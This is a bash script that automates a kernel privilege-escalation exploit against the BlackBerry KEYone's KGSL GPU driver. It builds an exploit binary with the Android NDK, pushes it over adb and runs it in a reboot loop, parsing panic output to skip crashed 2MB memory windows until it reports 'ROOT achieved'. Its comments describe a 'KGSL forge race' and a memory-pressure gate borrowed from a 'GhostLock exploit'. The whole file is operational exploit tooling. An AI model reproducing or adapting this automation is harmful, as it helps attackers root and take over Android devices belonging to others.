#!/usr/bin/env bash
# Fully automated KEYone KGSL arm64 root run:
#   build -> reboot -> run -> parse -> skip panicked 2MB window -> repeat
# until ROOT or the scan bands are exhausted. Survives stochastic race panics.
#
# Usage:  nohup bash tools/kgsl_auto.sh >/dev/null 2>&1 &
#         tail -f /tmp/kgsl_auto.log
set -u
cd "$(dirname "$0")/.." || exit 1
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
SRC_IN=tools/kgsl-a64-kread3.c
SRC_OUT=tools/kgsl-a64-rootscan.c
BIN=/tmp/kgsl-a64-rootscan
CON=/tmp/rootscan.console
LOG=/tmp/kgsl_auto.log
STATE=/tmp/rootscan_state
MAXTRY=${MAXTRY:-80}
TIMEOUT=${TIMEOUT:-150}

say() { printf '%s %s\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$LOG"; }

[ -f "$SRC_IN" ] || { say "[-] missing $SRC_IN"; exit 1; }
say "[*] generating + building rootscan"
python3 -I tools/gen_rootscan.py "$SRC_IN" "$SRC_OUT" >>"$LOG" 2>&1 || { say "[-] generation failed"; exit 1; }
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" >>"$LOG" 2>&1 || { say "[-] build failed"; exit 1; }
say "[*] built $BIN"

# state: START PHASE ; BS = start of the current band
START=0x48800000; PHASE=1; BS=0x48800000; END=0x4cc00000
if [ -f "$STATE" ]; then read -r START PHASE <"$STATE"; fi
set_band() {
    case "$PHASE" in
        1) BS=0x48800000; END=0x4cc00000 ;;
        2) BS=0x40000000; END=0x48800000 ;;
        3) BS=0x4d000000; END=0x50000000 ;;
        4) BS=0x50000000; END=0x60000000 ;;
        5) BS=0x60000000; END=0x70000000 ;;
        6) BS=0x70000000; END=0x80000000 ;;
        7) BS=0x80000000; END=0x90000000 ;;
        8) BS=0x90000000; END=0xB0000000 ;;
        9) BS=0xB0000000; END=0xD0000000 ;;
        10) BS=0xD0000000; END=0xF0000000 ;;
        11) BS=0xF0000000; END=0xFFE00000 ;;
        *) BS=0; END=0 ;;
    esac
}
set_band
# clamp a saved/resumed START into the current band
if [ "$(printf '%d' "$START")" -lt "$(printf '%d' "$BS")" ] || [ "$(printf '%d' "$START")" -ge "$(printf '%d' "$END")" ]; then START=$BS; fi
# optional narrow band for a focused test: BAND_END=0x86c00000 bash tools/kgsl_auto.sh
if [ -n "${BAND_END:-}" ] && [ "$(printf '%d' "$BAND_END")" -gt "$(printf '%d' "$START")" ]; then END=$BAND_END; fi

save_state() { printf '%s %s\n' "$START" "$PHASE" >"$STATE"; }

device_ready() {
    timeout 200 adb wait-for-device >/dev/null 2>&1 || return 1
    timeout 90 adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 45 ]; do sleep 2; i=$((i+1)); done; getprop sys.boot_completed' 2>/dev/null | grep -q 1
}

for TRY in $(seq 1 "$MAXTRY"); do
    if [ "$PHASE" -gt 11 ] || [ "$(printf '%d' "$END")" -le "$(printf '%d' "$START")" ]; then
        say "[-] scan bands exhausted (phase=$PHASE start=$START end=$END); stopping"
        break
    fi
    save_state

    if ! device_ready; then
        say "[-] device not ready (hung? power-cycle needed); exiting"
        exit 2
    fi
    say "[*] try $TRY phase=$PHASE scan $START..$END"
    timeout 20 adb reboot >/dev/null 2>&1 || true
    if ! device_ready; then
        say "[-] device did not come back after reboot; exiting"
        exit 2
    fi
    timeout 30 adb push "$BIN" /data/local/tmp/ >/dev/null 2>&1 || { say "[-] push failed"; sleep 3; continue; }

    # Memory gate: the KGSL forge race only lands in the same low-order-page
    # pressure regime the GhostLock exploit needs (without it every run dies
    # at "orphan not E page0"). wait_mem.sh is installed by keyone-install.
    timeout 330 adb shell 'sh /data/local/tmp/wait_mem.sh 45000 100' >/dev/null 2>&1 || true

    : > "$CON"
    timeout "$TIMEOUT" adb shell "chmod 755 /data/local/tmp/kgsl-a64-rootscan; env ALIAS=1 START=$START END=$END /data/local/tmp/kgsl-a64-rootscan" 2>&1 | tee "$CON" >/dev/null

    { echo "=== try $TRY $(date) phase=$PHASE START=$START END=$END"; cat "$CON"; } >>"$LOG"

    if grep -q "ROOT achieved" "$CON"; then
        say "[+] ROOT on try $TRY"
        adb shell 'cat /data/local/tmp/root_proof' 2>/dev/null | sed 's/^/[proof] /' | tee -a "$LOG"
        break
    fi
    if grep -q "window mapping broken" "$CON"; then
        say "[-] bulk window mapping FAILED (see [9] lines); stopping for debugging"
        break
    fi
    if grep -q "task not found in range" "$CON"; then
        say "[i] try $TRY: not found in this band; advancing phase"
        PHASE=$((PHASE+1)); set_band; START=$BS; save_state; sleep 2; continue
    fi

    LAST=$(grep '^\[8w\]' "$CON" 2>/dev/null | tail -1 | awk '{print $2}')
    if [ -n "$LAST" ]; then
        NEXT=$(printf '0x%x' $((0x$LAST + 0x200000)))
        say "[i] try $TRY: died at window 0x$LAST -> resuming at $NEXT"
        START=$NEXT
        if [ "$(printf '%d' "$START")" -ge "$(printf '%d' "$END")" ]; then
            PHASE=$((PHASE+1)); set_band; START=$BS
        fi
        save_state
    else
        say "[i] try $TRY: early death before scan (race panic); retrying same window"
    fi
    sleep 2
done

say "[*] done (state: phase=$PHASE start=$START). Proof: adb shell cat /data/local/tmp/root_proof"
